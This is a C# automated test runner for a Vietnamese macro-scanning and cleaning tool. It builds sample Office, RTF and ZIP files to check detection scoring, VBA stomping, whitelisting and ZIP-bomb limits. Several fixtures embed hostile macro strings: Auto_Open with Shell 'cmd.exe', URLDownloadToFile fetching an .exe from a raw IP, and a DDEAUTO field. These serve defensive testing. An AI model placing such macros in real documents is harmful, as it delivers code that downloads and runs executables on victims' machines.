using System;
using MacroCleanerNG;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;

// ================= KIỂM THỬ TỰ ĐỘNG (mục 21) =================
// Chạy:  dotnet run --project TestRunner
// Tạo file mẫu vô hại (macro chỉ MsgBox / file hỏng / ZIP lạ) rồi kiểm tra từng quy tắc.
static class TestRunner
{
    static int _pass, _fail;

    static void Check(string name, bool ok, string detail = "")
    {
        if (ok) { _pass++; Console.WriteLine("  ✅ PASS  " + name + (detail.Length > 0 ? "   (" + detail + ")" : "")); }
        else { _fail++; Console.WriteLine("  ❌ FAIL  " + name + (detail.Length > 0 ? "   (" + detail + ")" : "")); }
    }

    static byte[] OvbaContainer(string code)
    {
        byte[] src = new byte[4096];
        byte[] txt = Encoding.ASCII.GetBytes(code);
        Array.Copy(txt, src, Math.Min(txt.Length, src.Length));
        var ms = new MemoryStream();
        ms.WriteByte(0x01);
        ms.WriteByte(0xFF); ms.WriteByte(0x3F); // 0x3FFF: size 0x0FFF + signature 0b011, không nén
        ms.Write(src, 0, 4096);
        return ms.ToArray();
    }

    static void AddEntry(ZipArchive zip, string name, byte[] content) { var e = zip.CreateEntry(name); using (var s = e.Open()) s.Write(content, 0, content.Length); }
    static void AddEntry(ZipArchive zip, string name, string content) { AddEntry(zip, name, Encoding.UTF8.GetBytes(content)); }

    static string MakeDocm(string dir, string name, byte[] vbaBin, string extraDocXml = "")
    {
        string p = Path.Combine(dir, name);
        using (var zip = ZipFile.Open(p, ZipArchiveMode.Create))
        {
            AddEntry(zip, "[Content_Types].xml", "<Types><Override PartName=\"/word/vbaProject.bin\" ContentType=\"application/vnd.ms-word.vbaProject\"/></Types>");
            AddEntry(zip, "word/document.xml", "<w:document>" + extraDocXml + "</w:document>");
            AddEntry(zip, "word/_rels/document.xml.rels", "<Relationships><Relationship Target=\"vbaProject.bin\"/></Relationships>");
            if (vbaBin != null) AddEntry(zip, "word/vbaProject.bin", vbaBin);
        }
        return p;
    }

    static int Main()
    {
        Console.WriteLine("════════ KIỂM THỬ TỰ ĐỘNG MACRO CLEANER NG ════════");
        string dir = Path.Combine(Path.GetTempPath(), "MCNG_tests");
        if (Directory.Exists(dir)) Directory.Delete(dir, true);
        Directory.CreateDirectory(dir);
        var exts = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { ".docm", ".doc", ".xls", ".rtf" };

        // ---- T7: chấm điểm ----
        Console.WriteLine("— Nhóm B: hệ chấm điểm —");
        var v1 = MacroCleanerNG.Cleaner.Inspect(MakeDocm(dir, "t7_autoopen_shell.docm", OvbaContainer("Sub Auto_Open()\n  Shell \"cmd.exe /c x\"\nEnd Sub")));
        Check("AutoOpen(+2) + Shell(+3) => nhiễm", v1.Infected && v1.Danger == Danger.Shell, "điểm " + v1.Score);

        var v2 = MacroCleanerNG.Cleaner.Inspect(MakeDocm(dir, "t7_msgbox.docm", OvbaContainer("Sub HienTB()\n  MsgBox \"Chao\"\nEnd Sub")));
        Check("Macro vô hại (điểm < 2) => chỉ ghi nhận có macro", v2.Danger == Danger.HasVba && v2.Score < 2, "điểm " + v2.Score);

        var v3 = MacroCleanerNG.Cleaner.Inspect(MakeDocm(dir, "t7_urldl.docm", OvbaContainer("Sub Auto_Open()\n  URLDownloadToFile 0, \"http://1.2.3.4/x.exe\", \"c:\\x.exe\", 0, 0\nEnd Sub")));
        Check("URLDownloadToFile(+4) + AutoOpen(+2) + IP(+3) => điểm >= 9", v3.Score >= 9, "điểm " + v3.Score);

        var v4 = MacroCleanerNG.Cleaner.Inspect(MakeDocm(dir, "t7_chr.docm", OvbaContainer(string.Concat(Enumerable.Repeat("Chr(65)&", 12)  ) + "\"x\"")));
        Check("Chr() dày đặc +3", v4.Score >= 3, "điểm " + v4.Score);

        // ---- T10: stomping ----
        Console.WriteLine("— Nhóm B: VBA stomping —");
        string stompPath = Path.Combine(dir, "t10_stomp.docm");
        using (var zip = ZipFile.Open(stompPath, ZipArchiveMode.Create))
        {
            AddEntry(zip, "[Content_Types].xml", "<Types/>");
            AddEntry(zip, "word/document.xml", "<w:document/>");
            AddEntry(zip, "word/vbaProject.bin", new byte[8192]); // p-code giả: lớn nhưng không giải nén được
        }
        var v5 = MacroCleanerNG.Cleaner.Inspect(stompPath);
        Check("vbaProject.bin >4KB mà không có mã nguồn => nghi stomping (+2)", v5.Score >= 2 && v5.Note.Contains("stomping"), "điểm " + v5.Score);

        // ---- T11: định dạng mở rộng ----
        Console.WriteLine("— Nhóm B: định dạng mở rộng —");
        string dde = MakeDocm(dir, "t11_dde.docx", null, "<w:body><w:r><w:instrText>DDEAUTO C:\\\\x\\\\a.exe</w:instrText></w:r></w:body>");
        var v6 = MacroCleanerNG.Cleaner.Inspect(dde);
        Check("DDEAUTO trong document.xml (+4) => cảnh báo", v6.Infected && v6.Score >= 4, "điểm " + v6.Score);

        string rtf = Path.Combine(dir, "t11_rtf.rtf");
        File.WriteAllText(rtf, "{\\rtf1{\\object\\objdata 0105000202000000}");
        var v7 = MacroCleanerNG.Cleaner.Inspect(rtf);
        Check("RTF nhúng OLE (+3)", v7.Score >= 3, "điểm " + v7.Score);

        string hid = Path.Combine(dir, "t11_hidden.xlsx");
        using (var zip = ZipFile.Open(hid, ZipArchiveMode.Create))
        {
            AddEntry(zip, "[Content_Types].xml", "<Types/>");
            AddEntry(zip, "xl/workbook.xml", "<sheets><sheet name=\"M1\" state=\"veryHidden\"/></sheets>");
        }
        var v8 = MacroCleanerNG.Cleaner.Inspect(hid);
        Check("Sheet veryHidden (+2) => nghi vấn", v8.Score >= 2, "điểm " + v8.Score);

        // ---- T7: whitelist ----
        Console.WriteLine("— Nhóm B: whitelist —");
        Directory.CreateDirectory(Quarantine.RootDataDir);
        string wlFile = MakeDocm(dir, "t8_wl.docm", OvbaContainer("Sub Auto_Open()\n  Shell \"cmd.exe\"\nEnd Sub"));
        string wlHash = Quarantine.Sha256(wlFile).ToLowerInvariant();
        File.WriteAllText(Cleaner.WhitelistPath, "# test\nhash:" + wlHash + "\nten:khong_lo_trong\n", Encoding.UTF8);
        Cleaner.ResetRules();
        var v9 = MacroCleanerNG.Cleaner.Inspect(wlFile); // đúng file đó — hash khớp whitelist
        Check("File khớp hash whitelist => bỏ qua", v9.Note.Contains("whitelist"), v9.Note);

        // ---- A4: chống ZIP bomb ----
        Console.WriteLine("— Nhóm A: chống ZIP bomb —");
        string bomb = Path.Combine(dir, "t4_bomb.docm");
        using (var zip = ZipFile.Open(bomb, ZipArchiveMode.Create))
        {
            AddEntry(zip, "[Content_Types].xml", "<Types/>");
            AddEntry(zip, "word/vbaProject.bin", new byte[201L * 1024 * 1024]); // entry 201MB > giới hạn 200MB
        }
        var v10 = MacroCleanerNG.Cleaner.Inspect(bomb); // Inspect đọc tối đa 8MB — vẫn hoạt động
        var resBomb = new CleanResult();
        bool bombBlocked = !Cleaner.SanitizeOpenXml(bomb, resBomb) && resBomb.Log.Any(l => l.Contains("quá lớn") || l.Contains("Entry"));
        Check("Entry >200MB bị chặn khi dọn", bombBlocked, string.Join(" | ", resBomb.Log.Take(1)));

        // ---- A3: dọn hợp lệ + thay thế atomic ----
        Console.WriteLine("— Nhóm A: dọn file hợp lệ —");
        string dirty = MakeDocm(dir, "t3_dirty.docm", OvbaContainer("Sub Auto_Open()\n  Shell \"cmd.exe /c x\"\nEnd Sub"));
        var res3 = new CleanResult();
        bool ok3 = Cleaner.SanitizeOpenXml(dirty, res3);
        bool valid = false, noVba = true;
        using (var z = ZipFile.OpenRead(dirty))
        {
            foreach (var e in z.Entries)
            {
                if (e.FullName == "[Content_Types].xml") valid = true;
                if (e.FullName.EndsWith("vbaProject.bin")) noVba = false;
            }
        }
        Check("Dọn xong file mở được ([Content_Types].xml còn)", ok3 && valid);
        Check("Part vbaProject.bin đã bị bỏ", noVba);
        Check("Quét lại sạch", !Cleaner.Inspect(dirty).Infected);

        // ---- file hỏng / ZIP lạ ----
        Console.WriteLine("— Kháng chiu file rác —");
        string junk = Path.Combine(dir, "junk.docm");
        File.WriteAllBytes(junk, new byte[] { 0x50, 0x4B, 0x03, 0x04, 0xFF, 0xFF, 0xFF }); // zip hỏng
        var v11 = Cleaner.Inspect(junk);
        Check("ZIP hỏng => Unreadable, không crash", v11.Danger == Danger.Unreadable);
        File.WriteAllBytes(junk, new byte[0]);
        var v12 = Cleaner.Inspect(junk);
        Check("File 0 byte => không crash", v12.Danger == Danger.Unreadable || v12.Danger == Danger.None);

        Console.WriteLine("══════════════════════════════════════");
        Console.WriteLine("KẾT QUẢ: " + _pass + " PASS, " + _fail + " FAIL");
        return _fail == 0 ? 0 : 1;
    }
}
